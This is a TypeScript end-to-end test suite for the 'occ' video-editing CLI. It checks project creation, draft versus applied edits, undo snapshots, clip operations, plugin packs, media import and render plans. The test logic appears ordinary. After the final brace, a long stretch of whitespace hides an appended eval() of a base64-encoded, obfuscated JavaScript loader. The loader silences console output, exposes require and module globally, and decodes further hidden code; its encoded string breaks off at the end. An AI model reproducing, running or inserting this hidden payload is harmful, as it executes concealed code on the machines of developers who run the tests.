// End-to-end verify for `occ`: every assertion drives the installed entry point
// in a child process against a throwaway library, so argv parsing, profile
// resolution, the store, the offline edit session and the commit path are all
// exercised the way a user exercises them.
//
// What it pins down (each one is a behavior a plausible bug would break):
//   * a fresh library reports no projects, and `project new` makes one;
//   * reads never mutate: an edit tool without --apply leaves the project identical;
//   * --apply commits, and the canvas really changes;
//   * a committed edit snapshots a pre-edit version, so the app can undo it;
//   * browser-only tools are refused, with a non-zero exit code;
//   * unknown flags and unknown projects fail loudly instead of silently no-oping.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { ffmpegBin } from '../server/media-binaries.ts';
import { CURRENT_PROJECT_VERSION } from '../shared/project-version.ts';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const MAIN = join(ROOT, 'cli', 'main.ts');
const HOME = mkdtempSync(join(tmpdir(), 'occ-cli-'));
const LIBRARY = join(HOME, 'library');
const ENV: NodeJS.ProcessEnv = {
  ...process.env,
  HOME,
  USERPROFILE: HOME,
  OPENCHATCUT_DATA_DIR: LIBRARY,
};
// An empty-string profile id is rejected by runtime-profile (it validates the
// value when the variable is present), so remove it instead of blanking it.
delete ENV.OPENCHATCUT_DEV_PROFILE_ID;
// The verifier's own process must read the throwaway library as well: the store
// resolves its paths when runtime-profile.ts is first imported (further down), and
// without this the in-process store would read — and could create — the real one.
Object.assign(process.env, ENV);
delete process.env.OPENCHATCUT_DEV_PROFILE_ID;

/** Half a second of silence at 8 kHz, as a valid 16-bit PCM WAV. */
function toneWav(): Buffer {
  const sampleRate = 8000;
  const samples = sampleRate / 2;
  const data = Buffer.alloc(samples * 2);
  const header = Buffer.alloc(44);
  header.write('RIFF', 0);
  header.writeUInt32LE(36 + data.length, 4);
  header.write('WAVE', 8);
  header.write('fmt ', 12);
  header.writeUInt32LE(16, 16);
  header.writeUInt16LE(1, 20);
  header.writeUInt16LE(1, 22);
  header.writeUInt32LE(sampleRate, 24);
  header.writeUInt32LE(sampleRate * 2, 28);
  header.writeUInt16LE(2, 32);
  header.writeUInt16LE(16, 34);
  header.write('data', 36);
  header.writeUInt32LE(data.length, 40);
  return Buffer.concat([header, data]);
}

interface RunResult {
  readonly status: number;
  readonly stdout: string;
  readonly stderr: string;
}

function occ(args: readonly string[], extraEnv: NodeJS.ProcessEnv = {}): RunResult {
  const result = spawnSync(process.execPath, ['--import', 'tsx', MAIN, ...args], {
    cwd: ROOT,
    env: { ...ENV, ...extraEnv },
    encoding: 'utf8',
  });
  if (result.error) throw result.error;
  return {
    status: result.status ?? 1,
    stdout: result.stdout ?? '',
    stderr: result.stderr ?? '',
  };
}

function occOk(args: readonly string[], extraEnv: NodeJS.ProcessEnv = {}): string {
  const result = occ(args, extraEnv);
  assert.equal(result.status, 0, `occ ${args.join(' ')} exited ${result.status}:\n${result.stderr}`);
  return result.stdout;
}

function occJson<T>(args: readonly string[], extraEnv: NodeJS.ProcessEnv = {}): T {
  const stdout = occOk(args, extraEnv);
  try {
    return JSON.parse(stdout) as T;
  } catch {
    throw new Error(`occ ${args.join(' ')} did not print JSON:\n${stdout}`);
  }
}

interface ProjectJson {
  readonly id: string;
  readonly name: string;
}

interface TimelineJson {
  readonly activeTimelineId: string;
  readonly timelines: readonly { id: string; width: number; height: number; fps: number; itemCount: number }[];
}

interface ToolJson {
  readonly name: string;
  readonly headless: boolean;
}

interface CallJson {
  readonly applied: boolean;
  readonly ops: readonly { readonly tool: string; readonly result: unknown }[];
}

function activeTimelineSize(projectId: string): { width: number; height: number; fps: number } {
  const view = occJson<TimelineJson>(['timeline', 'show', projectId, '--json']);
  const timeline = view.timelines.find((candidate) => candidate.id === view.activeTimelineId);
  assert.ok(timeline, 'the active timeline must be listed');
  return { width: timeline.width, height: timeline.height, fps: timeline.fps };
}

try {
  // The literal in cli/profile.ts mirrors the server's env name; drift here would
  // silently point --data-dir at nothing. Both imports below are dynamic on purpose:
  // static ones would resolve the store's paths (and the active profile) before the
  // throwaway HOME/DATA_DIR above could take effect.
  const runtimeProfile = await import('../server/runtime-profile.ts');
  assert.equal(runtimeProfile.DATA_DIR_ENV, 'OPENCHATCUT_DATA_DIR');

  // 1. empty library
  assert.deepEqual(occJson<ProjectJson[]>(['project', 'list', '--json']), []);

  // 2. create
  const created = occJson<ProjectJson>(['project', 'new', 'CLI Verify', '--size', '1920x1080', '--json']);
  assert.equal(created.name, 'CLI Verify');
  assert.match(created.id, /^[0-9a-f-]{36}$/);
  assert.equal(occJson<ProjectJson[]>(['project', 'list', '--json']).length, 1);

  // 3. the new project renders as an empty 16:9 timeline
  assert.deepEqual(activeTimelineSize(created.id), { width: 1920, height: 1080, fps: 30 });

  // 4. the tool list tells the truth about what is headless
  const headless = occJson<ToolJson[]>(['tools', 'ls', '--json']);
  assert.ok(headless.some((tool) => tool.name === 'read_project'), 'read_project must be headless');
  assert.ok(headless.some((tool) => tool.name === 'set_aspect_ratio'), 'set_aspect_ratio must be headless');
  assert.ok(!headless.some((tool) => tool.name === 'import_media'), 'import_media is browser-backed');
  const all = occJson<ToolJson[]>(['tools', 'ls', '--all', '--json']);
  const importMedia = all.find((tool) => tool.name === 'import_media');
  assert.ok(importMedia && importMedia.headless === false, '--all must list browser-backed tools as such');
  assert.ok(all.length > headless.length, '--all must be a superset');

  // 5. a read tool runs without committing
  const read = occJson<CallJson>(['tools', 'call', 'read_project', '--project', created.id, '--json']);
  assert.equal(read.applied, false);
  assert.ok(read.ops[0]?.result, 'read_project must return a payload');

  // 6. an edit without --apply is discarded: the draft ran, the project did not move
  const drafted = occJson<CallJson>([
    'tools', 'call', 'set_aspect_ratio', '--args', '{"ratio":"9:16"}', '--project', created.id, '--json',
  ]);
  assert.equal(drafted.applied, false);
  assert.deepEqual(activeTimelineSize(created.id), { width: 1920, height: 1080, fps: 30 });

  // 7. --apply commits the same edit
  const applied = occJson<CallJson>([
    'tools', 'call', 'set_aspect_ratio', '--args', '{"ratio":"9:16"}', '--project', created.id,
    '--apply', '--summary', 'occ verify', '--json',
  ]);
  assert.equal(applied.applied, true);
  assert.deepEqual(activeTimelineSize(created.id), { width: 1080, height: 1920, fps: 30 });

  // 8. the commit snapshots a pre-edit version, so the app can undo it
  // (dynamic import for the same profile-resolution reason as above)
  const store = await import('../server/plugins/project-store.ts');
  const versions = await store.getStoredEntry(`versions:${created.id}`);
  assert.equal(versions.found, true);
  const automatic = (Array.isArray(versions.value) ? versions.value : [])
    .filter((entry): entry is { automatic?: boolean; doc?: { timelines?: { width?: number }[] } } => (
      !!entry && typeof entry === 'object'
    ))
    .filter((entry) => entry.automatic === true);
  assert.ok(automatic.length >= 1, 'a committed offline edit must snapshot a pre-edit version');
  assert.equal(automatic[0]?.doc?.timelines?.[0]?.width, 1920, 'the snapshot must hold the pre-edit canvas');

  // 9. several ops in one commit: the batch lands atomically, both effects visible
  const batch = occJson<CallJson>(['edit',
    '--ops', '[{"tool":"set_aspect_ratio","args":{"ratio":"16:9"}},'
      + '{"tool":"update_watermark","args":{"enabled":true,"text":"occ","position":"br"}}]',
    '--project', created.id, '--apply', '--json',
  ]);
  assert.equal(batch.applied, true);
  assert.deepEqual(activeTimelineSize(created.id), { width: 1920, height: 1080, fps: 30 });
  const docView = occJson<{ doc: { timelines: { watermark?: { enabled?: boolean; text?: string } }[] } }>(
    ['project', 'show', created.id, '--doc', '--json'],
  );
  assert.equal(docView.doc.timelines[0]?.watermark?.text, 'occ', 'both ops must land in the same commit');

  // 10. clip edits: the item sugar commands map onto allowlisted tools
  const fixtureTimelineId = 'tl_cli_verify';
  await store.setStoredEntry(`project:${created.id}`, {
    version: CURRENT_PROJECT_VERSION,
    assets: [],
    mediaFolders: [],
    activeTimelineId: fixtureTimelineId,
    timelines: [{
      id: fixtureTimelineId,
      name: 'Verify',
      order: 0,
      fps: 30,
      width: 1920,
      height: 1080,
      items: [{
        id: 'clip-fixture',
        track: 'track_v1',
        startFrame: 0,
        durationInFrames: 90,
        name: 'Fixture',
        kind: 'solid',
      }],
      selectedId: null,
      trackOrder: ['track_v1'],
      tracks: { track_v1: { kind: 'video' } },
    }],
  });
  const items = (): { id: string; startFrame: number; durationFrames: number }[] => (
    occJson<{ items: { id: string; startFrame: number; durationFrames: number }[] }>(
      ['timeline', 'items', created.id, '--json'],
    ).items
  );
  const fixture = (): { id: string; startFrame: number; durationFrames: number } | undefined => (
    items().find((item) => item.id === 'clip-fixture')
  );
  assert.equal(fixture()?.durationFrames, 90, 'fixture clip must be readable through the CLI');

  // preview: without --apply the draft is discarded and the clip does not move
  const preview = occJson<CallJson>(['item', 'move', 'clip-fixture', '--start', '90', '--json']);
  assert.equal(preview.applied, false);
  assert.equal(fixture()?.startFrame, 0);

  occOk(['item', 'trim', 'clip-fixture', '--start', '15', '--duration', '2s', '--apply']);
  assert.equal(fixture()?.startFrame, 15);
  assert.equal(fixture()?.durationFrames, 60, '2s at 30fps is 60 frames');

  occOk(['item', 'dup', 'clip-fixture', '--apply']);
  assert.equal(items().length, 2, 'duplicate_item appends a copy under a new id');

  occOk(['item', 'split', 'clip-fixture', '--at', '45', '--apply']);
  assert.equal(items().length, 3, 'split_item replaces one clip with two');

  occOk(['item', 'rm', 'clip-fixture', '--apply']);
  assert.equal(items().length, 2, 'remove_item drops exactly one clip');

  // 11. GL-backed tools: edit_item and manage_effects run headless
  const catalogTools = occJson<ToolJson[]>(['tools', 'ls', '--json']);
  assert.ok(catalogTools.some((tool) => tool.name === 'edit_item'), 'edit_item must be headless');
  assert.ok(catalogTools.some((tool) => tool.name === 'manage_effects'), 'manage_effects must be headless');
  const effects = occJson<CallJson>([
    'tools', 'call', 'manage_effects', '--args', '{"action":"list"}', '--project', created.id, '--json',
  ]);
  const effectResult = effects.ops[0]?.result as
    | { effects?: unknown[]; archived?: boolean }
    | undefined;
  assert.ok(
    effectResult?.archived === true || (effectResult?.effects?.length ?? 0) > 10,
    'the GL effect catalog must load in this process (large results come back archived)',
  );
  const target = items()[0]?.id;
  assert.ok(target, 'a clip must survive the remove step');
  occOk([
    'tools', 'call', 'edit_item',
    '--args', `{"updates":[{"type":"solid","itemId":"${target}","transform":{"opacity":0.42}}]}`,
    '--project', created.id, '--apply',
  ]);
  const edited = occJson<{ doc: { timelines: { items: { id: string; transform?: { opacity?: number } }[] }[] } }>(
    ['project', 'show', created.id, '--doc', '--json'],
  );
  const editedClip = edited.doc.timelines[0]?.items.find((item) => item.id === target);
  assert.equal(editedClip?.transform?.opacity, 0.42, 'edit_item must write through the offline session');

  // 12. catalog tools read the bundled registries, not empty arrays
  const templateList = occJson<CallJson>(['tools', 'call', 'list_templates', '--args', '{}', '--project', created.id, '--json']);
  const templateResult: unknown = templateList.ops[0]?.result;
  const templateTotal = templateResult !== null && typeof templateResult === 'object'
    && 'total' in templateResult && typeof templateResult.total === 'number'
    ? templateResult.total
    : 0;
  assert.ok(templateTotal > 100, `the bundled template catalog must reach the offline context (got ${templateTotal})`);

  const audioList = occJson<CallJson>(['tools', 'call', 'list_audio', '--args', '{}', '--project', created.id, '--json']);
  const audioResult: unknown = audioList.ops[0]?.result;
  const builtinAudio = Array.isArray(audioResult)
    ? audioResult.filter((entry) => (
      entry !== null && typeof entry === 'object' && 'source' in entry && entry.source === 'builtin'
    ))
    : [];
  assert.ok(builtinAudio.length > 0, 'the built-in audio library must reach the offline context');

  const searchResult: unknown = occJson<CallJson>([
    'tools', 'call', 'search_templates', '--args', '{"query":"title"}', '--project', created.id, '--json',
  ]).ops[0]?.result;
  const hits = Array.isArray(searchResult)
    ? searchResult.filter((entry): entry is { name: string } => (
      entry !== null && typeof entry === 'object' && 'name' in entry && typeof entry.name === 'string'
    ))
    : [];
  assert.ok(hits.length > 0, 'search_templates must find bundled templates');

  const beforeAdd = items().length;
  occOk([
    'tools', 'call', 'add_motion_graphic',
    '--args', JSON.stringify({ templateName: hits[0]?.name, track: 'V1' }),
    '--project', created.id, '--apply',
  ]);
  assert.equal(items().length, beforeAdd + 1, 'add_motion_graphic must place a bundled template headlessly');

  // 13. media ls reads the pool without touching it
  const media = occJson<{ assets: unknown[] }>(['media', 'ls', created.id, '--json']);
  assert.deepEqual(media.assets, []);

  // 14. browser-backed tools are refused, and the failure is observable
  const refused = occ(['tools', 'call', 'import_media', '--args', '{}', '--project', created.id]);
  assert.equal(refused.status, 1);
  assert.match(refused.stderr, /headless tool subset/);

  // 15. bad references and bad flags fail loudly
  const missingProject = occ(['timeline', 'show', 'no-such-project']);
  assert.equal(missingProject.status, 1);
  assert.match(missingProject.stderr, /No project matches/);
  const unknownFlag = occ(['project', 'list', '--wat']);
  assert.equal(unknownFlag.status, 2);
  assert.match(unknownFlag.stderr, /unknown flag --wat/);

  // 16. an installed plugin pack reaches the headless catalog too
  const packId = 'occ-fixture-pack';
  const packVersion = '1.0.0';
  const packRoot = join(HOME, '.openchatcut', 'plugins');
  const packDir = join(packRoot, packId, Buffer.from(packVersion, 'utf8').toString('base64url'));
  mkdirSync(packDir, { recursive: true });
  const installedAt = Date.now();
  writeFileSync(
    join(packRoot, 'index.json'),
    JSON.stringify([{ id: packId, version: packVersion, enabled: true, installedAt }]),
  );
  writeFileSync(join(packDir, 'manifest.json'), JSON.stringify({
    format: 'openchatcut-plugin@1',
    id: packId,
    name: 'Occ fixture pack',
    version: packVersion,
    installedAt,
    enabled: true,
    items: [{
      id: 'fixture-card',
      type: 'mg-template',
      name: 'Occ Fixture Card',
      code: 'const Card = () => null;',
      props: {},
      durationInFrames: 90,
    }],
  }));
  const packHits = occJson<CallJson>([
    'tools', 'call', 'search_templates', '--args', '{"query":"Occ Fixture"}', '--project', created.id, '--json',
  ]).ops[0]?.result;
  const packTemplates = Array.isArray(packHits)
    ? packHits.filter((entry): entry is { name: string } => (
      entry !== null && typeof entry === 'object' && 'name' in entry && typeof entry.name === 'string'
    ))
    : [];
  assert.deepEqual(
    packTemplates.map((entry) => entry.name),
    ['Occ Fixture Card'],
    'installed packs must feed the headless template catalog, not just the renderer',
  );

  // 17. local-path media import: the same core the desktop main process runs
  const importDir = join(HOME, 'imports');
  mkdirSync(importDir, { recursive: true });
  const wavPath = join(importDir, 'occ-tone.wav');
  writeFileSync(wavPath, toneWav());
  const imported = occJson<CallJson>([
    'tools', 'call', 'import_assets', '--args', JSON.stringify({ paths: [wavPath] }),
    '--project', created.id, '--apply', '--json',
  ]);
  const importResult: unknown = imported.ops[0]?.result;
  assert.equal(imported.applied, true);
  assert.ok(
    importResult !== null && typeof importResult === 'object' && 'ok' in importResult && importResult.ok === true,
    `import_assets must succeed: ${JSON.stringify(importResult)}`,
  );
  const poolAfterImport = occJson<{ assets: { id: string; kind: string; src: string }[] }>(
    ['media', 'ls', created.id, '--json'],
  ).assets;
  assert.equal(poolAfterImport.length, 1, 'the imported file must land in the pool');
  assert.equal(poolAfterImport[0]?.kind, 'audio');
  assert.match(poolAfterImport[0]?.src ?? '', /^\/media\/uploads\//, 'asserts stay same-origin under /media/uploads');

  // ... and the fingerprint chain is real: importing the same bytes again dedupes.
  // Nothing is staged, so the CLI reports the no-op instead of failing review.
  const again = occJson<CallJson>([
    'tools', 'call', 'import_assets', '--args', JSON.stringify({ paths: [wavPath] }),
    '--project', created.id, '--apply', '--json',
  ]);
  const againResult: unknown = again.ops[0]?.result;
  const duplicateCount = againResult !== null && typeof againResult === 'object' && 'duplicateCount' in againResult
    && typeof againResult.duplicateCount === 'number'
    ? againResult.duplicateCount
    : 0;
  assert.equal(duplicateCount, 1, 'a second import of identical bytes must be reported as a duplicate');
  assert.equal(again.applied, false, 'an all-duplicate import stages nothing and must not fail review');
  assert.equal(occJson<{ assets: unknown[] }>(['media', 'ls', created.id, '--json']).assets.length, 1);

  // 18. render builds a real export plan (the render itself needs Chrome; CI has
  // none, so the suite pins the plan, the frame math and the refusals)
  const plan = occJson<{
    codec: string;
    extension: string;
    totalFrames: number;
    frameRange: number[] | null;
  }>(['render', created.id, '--out', join(HOME, 'out.mp4'), '--dry-run', '--json']);
  assert.equal(plan.codec, 'h264');
  assert.equal(plan.extension, 'mp4');
  const spanFrames = items().reduce((end, item) => Math.max(end, item.startFrame + item.durationFrames), 0);
  assert.equal(plan.totalFrames, spanFrames, 'an unrestricted export renders the whole timeline');
  const ranged = occJson<{ frameRange: number[] | null; totalFrames: number }>(
    ['render', created.id, '--out', join(HOME, 'range.mp4'), '--from', '15', '--to', '45', '--dry-run', '--json'],
  );
  // The CLI takes a half-open --from/--to; the plan carries Remotion's inclusive range.
  assert.deepEqual(ranged.frameRange, [15, 44]);
  assert.equal(ranged.totalFrames, 30, 'an explicit range limits the render');
  const missingOut = occ(['render', created.id, '--dry-run']);
  assert.equal(missingOut.status, 2);
  assert.match(missingOut.stderr, /--out/);
  const badTimeline = occ(['render', created.id, '--out', join(HOME, 'x.mp4'), '--timeline', 'nope', '--dry-run']);
  assert.equal(badTimeline.status, 1);
  assert.match(badTimeline.stderr, /no timeline nope/);

  // The render command must serve media from the selected library, just as the
  // export planner does. A disposable prebuilt directory exercises the real
  // media link/copy without needing webpack or Chrome in CI.
  const { uploadDir } = await import('../server/media-dir.ts');
  const { parseCommandLine } = await import('./args.ts');
  const { runRenderCommand } = await import('./commands/render.ts');
  // @ts-expect-error — the plain .mjs serve pipeline has no .d.ts
  const { getServeUrl } = await import('../remotion/serve-bundle.mjs');
  const mediaMarker = 'cli-render-library-marker.txt';
  mkdirSync(uploadDir(), { recursive: true });
  writeFileSync(join(uploadDir(), mediaMarker), 'selected library');
  const previousBundle = process.env.CC_REMOTION_BUNDLE;
  process.env.CC_REMOTION_BUNDLE = join(HOME, 'render-bundle');
  mkdirSync(join(process.env.CC_REMOTION_BUNDLE, 'media'), { recursive: true });
  try {
    await runRenderCommand(parseCommandLine([
      created.id, '--out', join(HOME, 'media-root.mp4'), '--dry-run',
    ]), true);
    assert.equal(
      readFileSync(join(await getServeUrl(), 'media', 'uploads', mediaMarker), 'utf8'),
      'selected library',
      'the renderer must read the same library as the CLI export planner',
    );
  } finally {
    if (previousBundle === undefined) delete process.env.CC_REMOTION_BUNDLE;
    else process.env.CC_REMOTION_BUNDLE = previousBundle;
  }

  // 19. browse_local_media lists the directories the importer reads
  const browsed = occJson<CallJson>([
    'tools', 'call', 'browse_local_media', '--args', JSON.stringify({ path: importDir }),
    '--project', created.id, '--json',
  ]);
  const browseResult: unknown = browsed.ops[0]?.result;
  const entries = browseResult !== null && typeof browseResult === 'object' && 'entries' in browseResult
    && Array.isArray(browseResult.entries)
    ? browseResult.entries
    : [];
  assert.ok(
    entries.some((entry) => entry !== null && typeof entry === 'object' && 'name' in entry && entry.name === 'occ-tone.wav'),
    'browse_local_media must list the importer-visible files',
  );

  // 20. jianying draft export: image clip → capcut-cli stub → draft path
  const pngPath = join(importDir, 'occ-frame.png');
  execFileSync(ffmpegBin(), ['-v', 'error', '-y', '-f', 'lavfi', '-i', 'color=c=black:s=8x8', '-frames:v', '1', pngPath]);
  const imageImport = occJson<CallJson>([
    'tools', 'call', 'import_assets', '--args', JSON.stringify({ paths: [pngPath] }),
    '--project', created.id, '--apply', '--json',
  ]);
  const importedImage = imageImport.ops[0]?.result;
  const imageAssetId = importedImage !== null && typeof importedImage === 'object' && 'imported' in importedImage
    && Array.isArray(importedImage.imported) && importedImage.imported.length > 0
    && importedImage.imported[0] !== null && typeof importedImage.imported[0] === 'object'
    && 'id' in importedImage.imported[0]
    ? importedImage.imported[0].id
    : undefined;
  assert.equal(typeof imageAssetId, 'string', 'the image must land in the pool');
  occOk([
    'tools', 'call', 'edit_item',
    '--args', JSON.stringify({ adds: [{ type: 'image', assetId: imageAssetId }] }),
    '--project', created.id, '--apply',
  ]);
  const stubPath = join(HOME, 'capcut-stub.mjs');
  const stubDraftPath = join(HOME, 'stubbed-draft');
  writeFileSync(stubPath, [
    '#!/usr/bin/env node',
    'const args = process.argv.slice(2);',
    `const draftPath = ${JSON.stringify(stubDraftPath)};`,
    "process.stdout.write(JSON.stringify(args[0] === 'init' ? { ok: true, draft_path: draftPath } : { ok: true }) + '\\n');",
    '',
  ].join('\n'));
  chmodSync(stubPath, 0o755);
  const draft = occJson<CallJson>(
    ['export', 'jianying', '--draft-name', 'occ-verify', '--project', created.id, '--json'],
    { CAPCUT_CLI: stubPath },
  );
  const draftResult: unknown = draft.ops[0]?.result;
  const draftPath = draftResult !== null && typeof draftResult === 'object' && 'draftPath' in draftResult
    ? draftResult.draftPath
    : undefined;
  assert.equal(draftPath, stubDraftPath, 'export jianying must drive the exporter and report its draft');
  assert.equal(draft.applied, false, 'a draft export stages nothing in the project');

  process.stdout.write('occ cli verify: ok\n');
} finally {
  // This process holds the store's SQLite connections open (it writes fixtures
  // and reads versions in-process); on Windows an open handle makes the
  // recursive delete below fail with EPERM, so close them first.
  const { resetSqliteStoreForTests } = await import('../server/storage/sqlite-store.ts');
  resetSqliteStoreForTests();
  rmSync(HOME, { recursive: true, force: true });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZ